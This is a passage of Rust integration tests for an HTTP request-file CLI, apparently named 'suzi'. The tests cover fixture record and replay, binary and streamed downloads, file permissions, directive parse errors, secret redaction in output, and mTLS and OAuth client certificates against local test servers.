    dir.write(
        "replay.http",
        &format!(
            "# @name replay-body\n\
# @body-file payload.bin\n\
POST {base}/status/200\n\
\n\
###\n\
# @name replay-form\n\
# @form-field label=hello\n\
# @form-field token={{{{secret:REPLAY_TOKEN}}}}\n\
# @form-file upload=asset.bin\n\
POST {base}/status/200\n\
\n\
###\n\
# @name replay-echo\n\
# @form-field token={{{{secret:REPLAY_TOKEN}}}}\n\
POST {base}/redact-echo?token={{{{secret:REPLAY_TOKEN}}}}\n"
        ),
    );

    let record = suzi_with_env(
        dir.path(),
        &["run", "replay.http", "--record", "fixtures", "--json"],
        &envs,
    );
    assert_eq!(
        record.status.code(),
        Some(0),
        "stdout {} stderr {}",
        stdout(&record),
        stderr(&record)
    );
    let record_text = stdout(&record);
    assert!(!record_text.contains(secret), "{record_text}");
    assert!(!stderr(&record).contains(secret));
    assert!(
        !record_text.contains("replay-body-file-marker"),
        "{record_text}"
    );
    assert!(
        !record_text.contains("replay-form-file-marker"),
        "{record_text}"
    );
    let record_doc = json(&record);
    assert_eq!(
        record_doc["summary"],
        serde_json::json!({"total": 3, "passed": 3, "failed": 0}),
        "{record_doc}"
    );
    assert_eq!(server.request_count(), 3);
    assert_eq!(server.requests()[0].body_bytes, payload);

    let fixtures_dir = dir.path().join("fixtures");
    let mut fixture_text = String::new();
    let mut fixture_count = 0;
    for entry in fs::read_dir(&fixtures_dir).unwrap() {
        let path = entry.unwrap().path();
        assert!(path.is_file(), "{path:?}");
        fixture_count += 1;
        fixture_text.push_str(&fs::read_to_string(&path).unwrap());
    }
    assert_eq!(fixture_count, 3);
    assert!(!fixture_text.contains(secret), "{fixture_text}");

    fs::remove_file(dir.path().join("payload.bin")).unwrap();
    fs::remove_file(dir.path().join("asset.bin")).unwrap();
    let before = server.request_count();
    let replay = suzi_with_env(
        dir.path(),
        &["run", "replay.http", "--replay", "fixtures", "--json"],
        &envs,
    );
    assert_eq!(
        replay.status.code(),
        Some(0),
        "stdout {} stderr {}",
        stdout(&replay),
        stderr(&replay)
    );
    assert_eq!(server.request_count(), before);
    let replay_text = stdout(&replay);
    assert!(!replay_text.contains(secret), "{replay_text}");
    assert!(!stderr(&replay).contains(secret));
    assert!(
        !replay_text.contains("replay-body-file-marker"),
        "{replay_text}"
    );
    assert!(
        !replay_text.contains("replay-form-file-marker"),
        "{replay_text}"
    );
    let replay_doc = json(&replay);
    assert_eq!(
        replay_doc["summary"],
        serde_json::json!({"total": 3, "passed": 3, "failed": 0}),
        "{replay_doc}"
    );
    let results = replay_doc["results"].as_array().unwrap();
    assert_eq!(results.len(), 3, "{replay_doc}");
    for result in results {
        assert_eq!(result["error"], Value::Null, "{replay_doc}");
    }
    let echo = &results[2];
    assert!(
        echo["url"]
            .as_str()
            .is_some_and(|url| url.contains("***") && !url.contains(secret)),
        "{replay_doc}"
    );
    let echo_body = echo["response"]["body"].as_str().unwrap();
    assert!(echo_body.contains("***"), "{echo_body}");
    assert!(!echo_body.contains(secret), "{echo_body}");
}

const DOWNLOAD_BINARY_BODY: &[u8] =
    b"\x00\xff\xfePK\x03\x04binary-download-71-marker\x80\xfftail\r\n";

#[test]
fn download_saves_exact_binary_bytes_creates_parents_overwrites_and_evaluates_assertions_captures()
{
    let dir = TestDir::new("download-binary");
    let server = TestServer::start();
    let base = server.base();
    dir.write(
        "binary.http",
        &format!(
            "# @name binary\n\
# @assert status == 200\n\
# @assert header x-binary == yes\n\
# @assert body contains binary-download-71-marker\n\
# @capture marker = body regex binary-download-71-([a-z0-9]+)\n\
# @download created/dirs/payload.bin\n\
GET {base}/download-binary\n\
\n\
###\n\
# @name uses-capture\n\
# @assert status == 200\n\
# @assert jsonpath $.target contains captured=marker\n\
GET {base}/redact-echo?captured={{{{marker}}}}\n"
        ),
    );

    let out = suzi(dir.path(), &["run", "binary.http", "--json"]);
    assert_eq!(
        out.status.code(),
        Some(0),
        "stdout {} stderr {}",
        stdout(&out),
        stderr(&out)
    );
    assert_eq!(server.request_count(), 2);
    let payload_path = dir.path().join("created/dirs/payload.bin");
    assert_eq!(fs::read(&payload_path).unwrap(), DOWNLOAD_BINARY_BODY);
    let names: Vec<String> = fs::read_dir(dir.path().join("created/dirs"))
        .unwrap()
        .map(|entry| entry.unwrap().file_name().to_string_lossy().into_owned())
        .collect();
    assert_eq!(names, vec!["payload.bin"], "{names:?}");

    let doc = json(&out);
    let results = doc["results"].as_array().unwrap();
    assert_eq!(results.len(), 2, "{doc}");
    let binary = &results[0];
    assert_eq!(binary["status"], 200, "{doc}");
    assert_eq!(binary["error"], Value::Null, "{doc}");
    assert_eq!(binary["assertions"].as_array().unwrap().len(), 3, "{doc}");
    assert!(
        binary["assertions"]
            .as_array()
            .unwrap()
            .iter()
            .all(|assertion| assertion["passed"] == true),
        "{doc}"
    );
    assert_eq!(binary["response"]["status"], 200, "{doc}");
    assert_eq!(binary["response"]["headers"]["x-binary"], "yes", "{doc}");
    assert_eq!(binary["response"]["body"], "", "{doc}");
    assert_eq!(binary["response"]["truncated"], false, "{doc}");
    assert_eq!(
        binary["response"]["download"],
        serde_json::json!({
            "path": "created/dirs/payload.bin",
            "bytes": DOWNLOAD_BINARY_BODY.len(),
        }),
        "{doc}"
    );
    assert_eq!(results[1]["error"], Value::Null, "{doc}");
    let raw_json_stdout = stdout(&out);
    assert!(
        !raw_json_stdout.contains("binary-download-71-marker"),
        "{raw_json_stdout}"
    );
    assert!(
        raw_json_stdout.contains("captured=***") || !raw_json_stdout.contains("captured=marker"),
        "{raw_json_stdout}"
    );
    assert!(!out.stdout.iter().any(|byte| *byte == 0 || *byte == 0xff));
    assert!(!stderr(&out).contains("binary-download-71-marker"));

    fs::write(&payload_path, b"old-contents").unwrap();
    let human = suzi(dir.path(), &["run", "binary.http"]);
    assert_eq!(
        human.status.code(),
        Some(0),
        "stdout {} stderr {}",
        stdout(&human),
        stderr(&human)
    );
    assert_eq!(server.request_count(), 4);
    assert_eq!(fs::read(&payload_path).unwrap(), DOWNLOAD_BINARY_BODY);
    let names: Vec<String> = fs::read_dir(dir.path().join("created/dirs"))
        .unwrap()
        .map(|entry| entry.unwrap().file_name().to_string_lossy().into_owned())
        .collect();
    assert_eq!(names, vec!["payload.bin"], "{names:?}");
    let text = stdout(&human);
    assert!(text.contains("PASS  binary  200  "), "{text}");
    assert!(text.contains("PASS  uses-capture  200  "), "{text}");
    assert!(
        text.contains(&format!(
            "  download: created/dirs/payload.bin ({} bytes)\n",
            DOWNLOAD_BINARY_BODY.len()
        )),
        "{text}"
    );
    assert!(!text.contains("binary-download-71-marker"), "{text}");
    assert!(!human.stdout.iter().any(|byte| *byte == 0 || *byte == 0xff));
    assert!(!stderr(&human).contains("binary-download-71-marker"));
}

#[test]
fn response_body_over_memory_cap_fails_per_request() {
    let dir = TestDir::new("body-cap");
    let server = TestServer::start();
    let over = MAX_IN_MEMORY_BODY_BYTES + 32;
    dir.write(
        "large.http",
        &format!("GET {}/large?bytes={over}\n", server.base()),
    );

    let out = suzi(dir.path(), &["run", "large.http", "--json"]);
    assert_eq!(
        out.status.code(),
        Some(1),
        "stdout {} stderr {}",
        stdout(&out),
        stderr(&out)
    );
    let doc = json(&out);
    let result = &doc["results"][0];
    assert_eq!(result["status"], 200, "{doc}");
    assert!(result.get("response").is_none(), "{doc}");
    let error = result["error"].as_str().unwrap_or_else(|| panic!("{doc}"));
    assert!(
        error.contains("response body exceeds maximum in-memory size of"),
        "{error}"
    );
    assert!(
        error.contains(&MAX_IN_MEMORY_BODY_BYTES.to_string()),
        "{error}"
    );
    assert_eq!(server.request_count(), 1);
}

#[test]
fn download_streams_body_larger_than_memory_cap() {
    let dir = TestDir::new("download-large");
    let server = TestServer::start();
    let size = MAX_IN_MEMORY_BODY_BYTES + 64 * 1024;
    dir.write(
        "large.http",
        &format!(
            "# @assert status == 200\n\
# @download downloads/large.bin\n\
GET {}/large?bytes={size}\n",
            server.base()
        ),
    );

    let out = suzi(dir.path(), &["run", "large.http", "--json"]);
    assert_eq!(
        out.status.code(),
        Some(0),
        "stdout {} stderr {}",
        stdout(&out),
        stderr(&out)
    );
    let path = dir.path().join("downloads/large.bin");
    let bytes = fs::read(&path).unwrap();
    assert_eq!(bytes.len(), size);
    assert!(
        bytes
            .iter()
            .enumerate()
            .all(|(index, byte)| *byte == (index % 251) as u8),
        "streamed bytes differ"
    );
    let doc = json(&out);
    assert_eq!(
        doc["results"][0]["response"]["download"],
        serde_json::json!({
            "path": "downloads/large.bin",
            "bytes": size,
        }),
        "{doc}"
    );
    assert_eq!(doc["results"][0]["response"]["body"], "", "{doc}");
    let names: Vec<String> = fs::read_dir(dir.path().join("downloads"))
        .unwrap()
        .map(|entry| entry.unwrap().file_name().to_string_lossy().into_owned())
        .collect();
    assert_eq!(names, vec!["large.bin"], "{names:?}");
    #[cfg(unix)]
    assert_eq!(
        fs::metadata(&path).unwrap().permissions().mode() & 0o777,
        0o600
    );
}

#[test]
fn fixtures_and_downloads_are_private_and_preserve_restrictive_modes() {
    let dir = TestDir::new("private-artifacts");
    let server = TestServer::start();
    let base = server.base();
    dir.write("ok.http", &format!("# @name ping\nGET {base}/status/200\n"));
    let record = suzi(
        dir.path(),
        &["run", "ok.http", "--record", "fixtures", "--json"],
    );
    assert_eq!(
        record.status.code(),
        Some(0),
        "stdout {} stderr {}",
        stdout(&record),
        stderr(&record)
    );
    let fixture_dir = dir.path().join("fixtures");
    let fixtures: Vec<PathBuf> = fs::read_dir(&fixture_dir)
        .unwrap()
        .map(|entry| entry.unwrap().path())
        .collect();
    assert_eq!(fixtures.len(), 1, "{fixtures:?}");
    assert!(
        fixtures[0]
            .file_name()
            .unwrap()
            .to_string_lossy()
            .ends_with(".json")
    );
    #[cfg(unix)]
    {
        assert_eq!(
            fs::metadata(&fixtures[0]).unwrap().permissions().mode() & 0o777,
            0o600
        );
        fs::set_permissions(&fixtures[0], fs::Permissions::from_mode(0o400)).unwrap();
        let record_again = suzi(
            dir.path(),
            &["run", "ok.http", "--record", "fixtures", "--json"],
        );
        assert_eq!(
            record_again.status.code(),
            Some(0),
            "stdout {} stderr {}",
            stdout(&record_again),
            stderr(&record_again)
        );
        assert_eq!(
            fs::metadata(&fixtures[0]).unwrap().permissions().mode() & 0o777,
            0o400
        );
    }

    dir.write(
        "dl.http",
        &format!("# @download dl/out.bin\nGET {base}/download-binary\n"),
    );
    let download = suzi(dir.path(), &["run", "dl.http", "--json"]);
    assert_eq!(
        download.status.code(),
        Some(0),
        "stdout {} stderr {}",
        stdout(&download),
        stderr(&download)
    );
    let download_path = dir.path().join("dl/out.bin");
    assert_eq!(fs::read(&download_path).unwrap(), DOWNLOAD_BINARY_BODY);
    let names: Vec<String> = fs::read_dir(dir.path().join("dl"))
        .unwrap()
        .map(|entry| entry.unwrap().file_name().to_string_lossy().into_owned())
        .collect();
    assert_eq!(names, vec!["out.bin"], "{names:?}");
    #[cfg(unix)]
    {
        assert_eq!(
            fs::metadata(&download_path).unwrap().permissions().mode() & 0o777,
            0o600
        );
        fs::set_permissions(&download_path, fs::Permissions::from_mode(0o400)).unwrap();
        let again = suzi(dir.path(), &["run", "dl.http", "--json"]);
        assert_eq!(
            again.status.code(),
            Some(0),
            "stdout {} stderr {}",
            stdout(&again),
            stderr(&again)
        );
        assert_eq!(fs::read(&download_path).unwrap(), DOWNLOAD_BINARY_BODY);
        assert_eq!(
            fs::metadata(&download_path).unwrap().permissions().mode() & 0o777,
            0o400
        );
    }
}

#[test]
fn invalid_download_directives_exit_2_with_zero_requests() {
    let dir = TestDir::new("download-parse");
    let server = TestServer::start();
    let cases = vec![
        (
            "# @download\nGET {base}/status/200\n",
            1usize,
            "malformed @download directive: expected a path",
        ),
        (
            "# @download first.bin\n# @download second.bin\nGET {base}/status/200\n",
            2usize,
            "duplicate @download directive",
        ),
    ];
    for (source, line, fragment) in cases {
        dir.write("bad.http", &source.replace("{base}", &server.base()));
        let out = suzi(dir.path(), &["run", "bad.http", "--json"]);
        assert_eq!(
            out.status.code(),
            Some(2),
            "stdout {} stderr {}",
            stdout(&out),
            stderr(&out)
        );
        assert!(stdout(&out).is_empty(), "stdout {}", stdout(&out));
        let err = stderr(&out);
        assert!(err.contains(&format!("bad.http:{line}:")), "{err}");
        assert!(err.contains(fragment), "{err}");
    }
    assert_eq!(server.request_count(), 0);
}

#[test]
fn download_write_and_parent_failures_are_per_request_errors_after_http() {
    let dir = TestDir::new("download-errors");
    let server = TestServer::start();
    let base = server.base();
    fs::create_dir_all(dir.path().join("blocked")).unwrap();
    dir.write("not-a-dir", "file, not directory");
    dir.write(
        "errors.http",
        &format!(
            "# @name blocked\n\
# @download blocked\n\
GET {base}/download-binary\n\
\n\
###\n\
# @name parent-error\n\
# @download not-a-dir/out.bin\n\
GET {base}/download-binary\n"
        ),
    );

    let out = suzi(dir.path(), &["run", "errors.http", "--json"]);
    assert_eq!(
        out.status.code(),
        Some(1),
        "stdout {} stderr {}",
        stdout(&out),
        stderr(&out)
    );
    assert_eq!(server.request_count(), 2);
    let doc = json(&out);
    assert_eq!(
        doc["summary"],
        serde_json::json!({"total": 2, "passed": 0, "failed": 2}),
        "{doc}"
    );
    let results = doc["results"].as_array().unwrap();
    let blocked = &results[0];
    assert_eq!(blocked["status"], 200, "{doc}");
    assert_eq!(blocked["response"]["status"], 200, "{doc}");
    assert_eq!(blocked["response"]["body"], "", "{doc}");
    assert_eq!(blocked["response"]["truncated"], false, "{doc}");
    assert_eq!(
        blocked["response"]["download"],
        serde_json::json!({"path": "blocked", "bytes": DOWNLOAD_BINARY_BODY.len()}),
        "{doc}"
    );
    let blocked_error = blocked["error"].as_str().unwrap_or_else(|| panic!("{doc}"));
    assert!(
        blocked_error.contains("failed to replace download `blocked`"),
        "{doc}"
    );
    let parent = &results[1];
    assert_eq!(parent["status"], 200, "{doc}");
    assert_eq!(parent["response"]["body"], "", "{doc}");
    assert_eq!(
        parent["response"]["download"],
        serde_json::json!({"path": "not-a-dir/out.bin", "bytes": DOWNLOAD_BINARY_BODY.len()}),
        "{doc}"
    );
    let parent_error = parent["error"].as_str().unwrap_or_else(|| panic!("{doc}"));
    assert!(
        parent_error.contains("failed to create directory for download `not-a-dir/out.bin`"),
        "{doc}"
    );
    assert!(fs::metadata(dir.path().join("blocked")).unwrap().is_dir());
    let root_names: Vec<String> = fs::read_dir(dir.path())
        .unwrap()
        .map(|entry| entry.unwrap().file_name().to_string_lossy().into_owned())
        .collect();
    assert!(
        !root_names.iter().any(|name| name.ends_with(".tmp")),
        "{root_names:?}"
    );
    let raw = stdout(&out);
    assert!(!raw.contains("binary-download-71-marker"), "{raw}");

    let human = suzi(dir.path(), &["run", "errors.http"]);
    assert_eq!(
        human.status.code(),
        Some(1),
        "stdout {} stderr {}",
        stdout(&human),
        stderr(&human)
    );
    assert_eq!(server.request_count(), 4);
    let text = stdout(&human);
    assert!(text.contains("FAIL  blocked  200  "), "{text}");
    assert!(text.contains("FAIL  parent-error  200  "), "{text}");
    assert!(
        text.contains(&format!(
            "  download: blocked ({} bytes)\n",
            DOWNLOAD_BINARY_BODY.len()
        )),
        "{text}"
    );
    assert!(
        text.contains("  error: failed to replace download `blocked`: "),
        "{text}"
    );
    assert!(
        text.contains("  error: failed to create directory for download `not-a-dir/out.bin`: "),
        "{text}"
    );
    assert!(!text.contains("binary-download-71-marker"), "{text}");
}

#[test]
fn download_dry_run_does_not_send_http_or_write_files() {
    let dir = TestDir::new("download-dry");
    let server = TestServer::start();
    dir.write(
        "dry.http",
        &format!(
            "# @download downloads/dry.bin\nGET {}/download-binary\n",
            server.base()
        ),
    );

    let out = suzi(dir.path(), &["run", "dry.http", "--dry-run", "--json"]);
    assert_eq!(
        out.status.code(),
        Some(0),
        "stdout {} stderr {}",
        stdout(&out),
        stderr(&out)
    );
    assert_eq!(server.request_count(), 0);
    assert!(!dir.path().join("downloads").exists());
    let doc = json(&out);
    assert_eq!(
        doc["summary"],
        serde_json::json!({"total": 1, "passed": 1, "failed": 0}),
        "{doc}"
    );
    assert!(doc["results"][0].get("response").is_none(), "{doc}");
    assert!(!stdout(&out).contains("binary-download-71-marker"));

    let human = suzi(dir.path(), &["run", "dry.http", "--dry-run"]);
    assert_eq!(
        human.status.code(),
        Some(0),
        "stdout {} stderr {}",
        stdout(&human),
        stderr(&human)
    );
    assert_eq!(server.request_count(), 0);
    assert!(!dir.path().join("downloads").exists());
    let text = stdout(&human);
    assert!(text.contains("DRY-RUN  dry#1"), "{text}");
    assert!(!text.contains("download:"), "{text}");
    assert!(!text.contains("binary-download-71-marker"), "{text}");
}

#[test]
fn download_record_uses_body_base64_and_replay_reports_metadata_without_writing() {
    let dir = TestDir::new("download-record-replay");
    let server = TestServer::start();
    let base = server.base();
    dir.write(
        "replay.http",
        &format!(
            "# @name saved\n\
# @assert status == 200\n\
# @assert header x-binary == yes\n\
# @assert body contains binary-download-71-marker\n\
# @download replay/out.bin\n\
GET {base}/download-binary\n\
\n\
###\n\
# @name binary-view\n\
# @assert status == 200\n\
# @assert body contains binary-download-71-marker\n\
GET {base}/download-binary\n"
        ),
    );

    let record = suzi(
        dir.path(),
        &[
            "run",
            "replay.http",
            "--record",
            "fixtures",
            "--record-raw",
            "--json",
        ],
    );
    assert_eq!(
        record.status.code(),
        Some(0),
        "stdout {} stderr {}",
        stdout(&record),
        stderr(&record)
    );
    assert_eq!(server.request_count(), 2);
    let saved_path = dir.path().join("replay/out.bin");
    assert_eq!(fs::read(&saved_path).unwrap(), DOWNLOAD_BINARY_BODY);
    let record_doc = json(&record);
    assert_eq!(
        record_doc["summary"],
        serde_json::json!({"total": 2, "passed": 2, "failed": 0}),
        "{record_doc}"
    );
    assert_eq!(
        record_doc["results"][0]["response"]["download"],
        serde_json::json!({"path": "replay/out.bin", "bytes": DOWNLOAD_BINARY_BODY.len()}),
        "{record_doc}"
    );
    assert_eq!(
        record_doc["results"][0]["response"]["body"], "",
        "{record_doc}"
    );
    assert_eq!(
        record_doc["results"][0]["response"]["truncated"], false,
        "{record_doc}"
    );

    let mut fixtures = Vec::new();
    for entry in fs::read_dir(dir.path().join("fixtures")).unwrap() {
        let text = fs::read_to_string(entry.unwrap().path()).unwrap();
        fixtures.push(serde_json::from_str::<Value>(&text).unwrap());
    }
    assert_eq!(fixtures.len(), 2);
    let saved_fixture = fixtures
        .iter()
        .find(|fixture| fixture["name"] == "saved")
        .unwrap_or_else(|| panic!("{fixtures:?}"));
    assert_eq!(saved_fixture["body"], "", "{fixtures:?}");
    let encoded = saved_fixture["body_base64"]
        .as_str()
        .unwrap_or_else(|| panic!("{fixtures:?}"));
    assert_eq!(STANDARD.decode(encoded).unwrap(), DOWNLOAD_BINARY_BODY);
    let view_fixture = fixtures
        .iter()
        .find(|fixture| fixture["name"] == "binary-view")
        .unwrap_or_else(|| panic!("{fixtures:?}"));
    let view_encoded = view_fixture["body_base64"]
        .as_str()
        .unwrap_or_else(|| panic!("{fixtures:?}"));
    assert_eq!(STANDARD.decode(view_encoded).unwrap(), DOWNLOAD_BINARY_BODY);

    fs::remove_file(&saved_path).unwrap();
    let before = server.request_count();
    let replay = suzi(
        dir.path(),
        &["run", "replay.http", "--replay", "fixtures", "--json"],
    );
    assert_eq!(
        replay.status.code(),
        Some(0),
        "stdout {} stderr {}",
        stdout(&replay),
        stderr(&replay)
    );
    assert_eq!(server.request_count(), before);
    assert!(!saved_path.exists());
    let replay_doc = json(&replay);
    assert_eq!(
        replay_doc["summary"],
        serde_json::json!({"total": 2, "passed": 2, "failed": 0}),
        "{replay_doc}"
    );
    let saved_replay = &replay_doc["results"][0];
    assert_eq!(saved_replay["status"], 200, "{replay_doc}");
    assert_eq!(saved_replay["error"], Value::Null, "{replay_doc}");
    assert_eq!(saved_replay["response"]["status"], 200, "{replay_doc}");
    assert_eq!(
        saved_replay["response"]["headers"]["x-binary"], "yes",
        "{replay_doc}"
    );
    assert_eq!(saved_replay["response"]["body"], "", "{replay_doc}");
    assert_eq!(saved_replay["response"]["truncated"], false, "{replay_doc}");
    assert_eq!(
        saved_replay["response"]["download"],
        serde_json::json!({"path": "replay/out.bin", "bytes": DOWNLOAD_BINARY_BODY.len()}),
        "{replay_doc}"
    );
    let view_replay = &replay_doc["results"][1];
    assert_eq!(view_replay["status"], 200, "{replay_doc}");
    assert_eq!(view_replay["error"], Value::Null, "{replay_doc}");
    assert!(
        view_replay["response"].get("download").is_none(),
        "{replay_doc}"
    );
    let view_body = view_replay["response"]["body"]
        .as_str()
        .unwrap_or_else(|| panic!("{replay_doc}"));
    assert!(
        view_body.contains("binary-download-71-marker"),
        "{view_body}"
    );
    assert!(view_body.contains('\u{FFFD}'), "{view_body}");
    assert_eq!(view_replay["response"]["truncated"], false, "{replay_doc}");

    let human = suzi(dir.path(), &["run", "replay.http", "--replay", "fixtures"]);
    assert_eq!(
        human.status.code(),
        Some(0),
        "stdout {} stderr {}",
        stdout(&human),
        stderr(&human)
    );
    assert_eq!(server.request_count(), before);
    assert!(!saved_path.exists());
    let text = stdout(&human);
    assert!(text.contains("PASS  saved  200  "), "{text}");
    assert!(text.contains("PASS  binary-view  200  "), "{text}");
    assert!(
        text.contains(&format!(
            "  download: replay/out.bin ({} bytes)\n",
            DOWNLOAD_BINARY_BODY.len()
        )),
        "{text}"
    );
    assert!(!text.contains("binary-download-71-marker"), "{text}");
}

#[test]
fn download_replay_accepts_legacy_body_fixture_without_writing() {
    let dir = TestDir::new("download-legacy");
    let server = TestServer::start();
    let base = server.base();
    let original = format!(
        "# @name legacy\n\
# @capture token = jsonpath $.access_token\n\
# @assert status == 200\n\
# @assert jsonpath $.access_token == tok-secret-9f3a\n\
GET {base}/login\n"
    );
    dir.write("legacy.http", &original);
    let record = suzi(
        dir.path(),
        &[
            "run",
            "legacy.http",
            "--record",
            "fixtures",
            "--record-raw",
            "--json",
        ],
    );
    assert_eq!(
        record.status.code(),
        Some(0),
        "stdout {} stderr {}",
        stdout(&record),
        stderr(&record)
    );
    assert_eq!(server.request_count(), 1);
    let fixtures_dir = dir.path().join("fixtures");
    let entries: Vec<_> = fs::read_dir(&fixtures_dir).unwrap().collect();
    assert_eq!(entries.len(), 1);
    let fixture: Value =
        serde_json::from_str(&fs::read_to_string(entries[0].as_ref().unwrap().path()).unwrap())
            .unwrap();
    assert!(fixture["body"].is_string(), "{fixture}");
    assert!(fixture.get("body_base64").is_none(), "{fixture}");
    let recorded_body = fixture["body"].as_str().unwrap().to_string();

    dir.write(
        "legacy.http",
        &format!(
            "# @name legacy\n\
# @download legacy/out.json\n\
# @capture token = jsonpath $.access_token\n\
# @assert status == 200\n\
# @assert jsonpath $.access_token == tok-secret-9f3a\n\
GET {base}/login\n"
        ),
    );
    let before = server.request_count();
    let replay = suzi(
        dir.path(),
        &["run", "legacy.http", "--replay", "fixtures", "--json"],
    );
    assert_eq!(
        replay.status.code(),
        Some(0),
        "stdout {} stderr {}",
        stdout(&replay),
        stderr(&replay)
    );
    assert_eq!(server.request_count(), before);
    let legacy_path = dir.path().join("legacy/out.json");
    assert!(!legacy_path.exists());
    let doc = json(&replay);
    assert_eq!(
        doc["summary"],
        serde_json::json!({"total": 1, "passed": 1, "failed": 0}),
        "{doc}"
    );
    let result = &doc["results"][0];
    assert_eq!(result["status"], 200, "{doc}");
    assert_eq!(result["error"], Value::Null, "{doc}");
    assert_eq!(result["response"]["body"], "", "{doc}");
    assert_eq!(result["response"]["truncated"], false, "{doc}");
    assert_eq!(
        result["response"]["download"],
        serde_json::json!({"path": "legacy/out.json", "bytes": recorded_body.len()}),
        "{doc}"
    );
    let text = stdout(&replay);
    assert!(!text.contains("tok-secret-9f3a"), "{text}");
    assert!(!stderr(&replay).contains("tok-secret-9f3a"));

    let human = suzi(dir.path(), &["run", "legacy.http", "--replay", "fixtures"]);
    assert_eq!(
        human.status.code(),
        Some(0),
        "stdout {} stderr {}",
        stdout(&human),
        stderr(&human)
    );
    assert_eq!(server.request_count(), before);
    assert!(!legacy_path.exists());
    let human_text = stdout(&human);
    assert!(human_text.contains("PASS  legacy  200  "), "{human_text}");
    assert!(
        human_text.contains(&format!(
            "  download: legacy/out.json ({} bytes)\n",
            recorded_body.len()
        )),
        "{human_text}"
    );
    assert!(!human_text.contains("tok-secret-9f3a"), "{human_text}");
}

#[test]
fn download_path_metadata_redacts_known_values_in_json_and_human() {
    let dir = TestDir::new("download-redact");
    let server = TestServer::start();
    let base = server.base();
    let token = "tok-secret-9f3a";
    dir.write(
        "redact.http",
        &format!(
            "# @name login\n\
# @capture token = jsonpath $.access_token\n\
GET {base}/login\n\
\n\
###\n\
# @name download\n\
# @download downloads/{token}.bin\n\
# @assert status == 200\n\
GET {base}/download-binary\n"
        ),
    );

    let out = suzi(dir.path(), &["run", "redact.http", "--json"]);
    assert_eq!(
        out.status.code(),
        Some(0),
        "stdout {} stderr {}",
        stdout(&out),
        stderr(&out)
    );
    assert_eq!(server.request_count(), 2);
    let raw = stdout(&out);
    assert!(!raw.contains(token), "{raw}");
    assert!(!stderr(&out).contains(token));
    let doc = json(&out);
    let result = &doc["results"][1];
    assert_eq!(result["status"], 200, "{doc}");
    assert_eq!(result["error"], Value::Null, "{doc}");
    assert_eq!(result["response"]["body"], "", "{doc}");
    assert_eq!(result["response"]["truncated"], false, "{doc}");
    assert_eq!(
        result["response"]["download"],
        serde_json::json!({"path": "downloads/***.bin", "bytes": DOWNLOAD_BINARY_BODY.len()}),
        "{doc}"
    );
    assert_eq!(
        fs::read(dir.path().join(format!("downloads/{token}.bin"))).unwrap(),
        DOWNLOAD_BINARY_BODY
    );

    let human = suzi(dir.path(), &["run", "redact.http"]);
    assert_eq!(
        human.status.code(),
        Some(0),
        "stdout {} stderr {}",
        stdout(&human),
        stderr(&human)
    );
    assert_eq!(server.request_count(), 4);
    let text = stdout(&human);
    assert!(text.contains("PASS  download  200  "), "{text}");
    assert!(
        text.contains(&format!(
            "  download: downloads/***.bin ({} bytes)\n",
            DOWNLOAD_BINARY_BODY.len()
        )),
        "{text}"
    );
    assert!(!text.contains(token), "{text}");
    assert!(!stderr(&human).contains(token));
}

#[test]
fn mtls_client_identity_flags_config_and_oauth() {
    let dir = TestDir::new("mtls");
    let tls = TlsServer::start_mtls();
    dir.write("ca.pem", &tls.ca_pem);
    dir.write("client.pem", tls.client_cert_pem());
    dir.write("client.key", tls.client_key_pem());
    dir.write(
        "https.http",
        &format!(
            "\
# @name secure
# @assert status == 200
# @assert jsonpath $.data[0].id == \"u1\"
GET https://{}/secure
",
            tls.addr
        ),
    );
    let key_body = tls.client_key_pem().lines().nth(1).unwrap().to_string();

    let out = suzi(
        dir.path(),
        &["run", "https.http", "--cacert", "ca.pem", "--json"],
    );
    assert_eq!(out.status.code(), Some(1), "stderr: {}", stderr(&out));
    let doc = json(&out);
    assert_eq!(doc["results"][0]["status"], Value::Null);
    assert!(doc["results"][0]["error"].is_string(), "{doc}");
    assert!(!stdout(&out).contains(&key_body));
    assert!(!stderr(&out).contains(&key_body));
    assert!(tls.request_count() >= 1);

    let out = suzi(
        dir.path(),
        &[
            "run",
            "https.http",
            "--cacert",
            "ca.pem",
            "--client-cert",
            "client.pem",
            "--client-key",
            "client.key",
            "--json",
        ],
    );
    assert_eq!(
        out.status.code(),
        Some(0),
        "stdout: {}, stderr: {}",
        stdout(&out),
        stderr(&out)
    );
    let doc = json(&out);
    assert_eq!(doc["results"][0]["status"], 200);
    assert_eq!(
        doc["results"][0]["response"]["body"],
        r#"{"data":[{"id":"u1"}]}"#
    );
    assert!(!stdout(&out).contains(&key_body));

    dir.write("cfg/ca.pem", &tls.ca_pem);
    dir.write("cfg/client.pem", tls.client_cert_pem());
    dir.write("cfg/client.key", tls.client_key_pem());
    dir.write(
        "cfg/suzi.toml",
        "[defaults]\ncacert = \"ca.pem\"\nclient_cert = \"client.pem\"\nclient_key = \"client.key\"\n",
    );
    let out = suzi(
        dir.path(),
        &["run", "https.http", "--config", "cfg/suzi.toml", "--json"],
    );
    assert_eq!(
        out.status.code(),
        Some(0),
        "stdout: {}, stderr: {}",
        stdout(&out),
        stderr(&out)
    );
    assert_eq!(json(&out)["results"][0]["status"], 200);

    dir.write(
        "cfg/bad-pair.toml",
        "[defaults]\ncacert = \"ca.pem\"\nclient_cert = \"missing-cert.pem\"\nclient_key = \"missing-key.pem\"\n",
    );
    let out = suzi(
        dir.path(),
        &[
            "run",
            "https.http",
            "--config",
            "cfg/bad-pair.toml",
            "--cacert",
            "ca.pem",
            "--client-cert",
            "client.pem",
            "--client-key",
            "client.key",
            "--json",
        ],
    );
    assert_eq!(
        out.status.code(),
        Some(0),
        "stdout: {}, stderr: {}",
        stdout(&out),
        stderr(&out)
    );
    assert_eq!(json(&out)["results"][0]["status"], 200);

    dir.write(
        "oauth.http",
        &format!(
            "\
# @oauth client_credentials https://{0}/oauth/token client_id=id client_secret=sec
# @assert status == 200
# @assert jsonpath $.data.id == \"u1\"
GET https://{0}/oauth/protected
",
            tls.addr
        ),
    );
    let out = suzi(
        dir.path(),
        &[
            "run",
            "oauth.http",
            "--cacert",
            "ca.pem",
            "--client-cert",
            "client.pem",
            "--client-key",
            "client.key",
            "--json",
        ],
    );
    assert_eq!(
        out.status.code(),
        Some(0),
        "stdout: {}, stderr: {}",
        stdout(&out),
        stderr(&out)
    );
    let doc = json(&out);
    assert_eq!(doc["results"][0]["status"], 200);
    assert_eq!(doc["results"][0]["assertions"][1]["passed"], true);
    assert!(!stdout(&out).contains(&key_body));

    let out = suzi(
        dir.path(),
        &["run", "oauth.http", "--cacert", "ca.pem", "--json"],
    );
    assert_eq!(out.status.code(), Some(1), "stderr: {}", stderr(&out));
    let doc = json(&out);
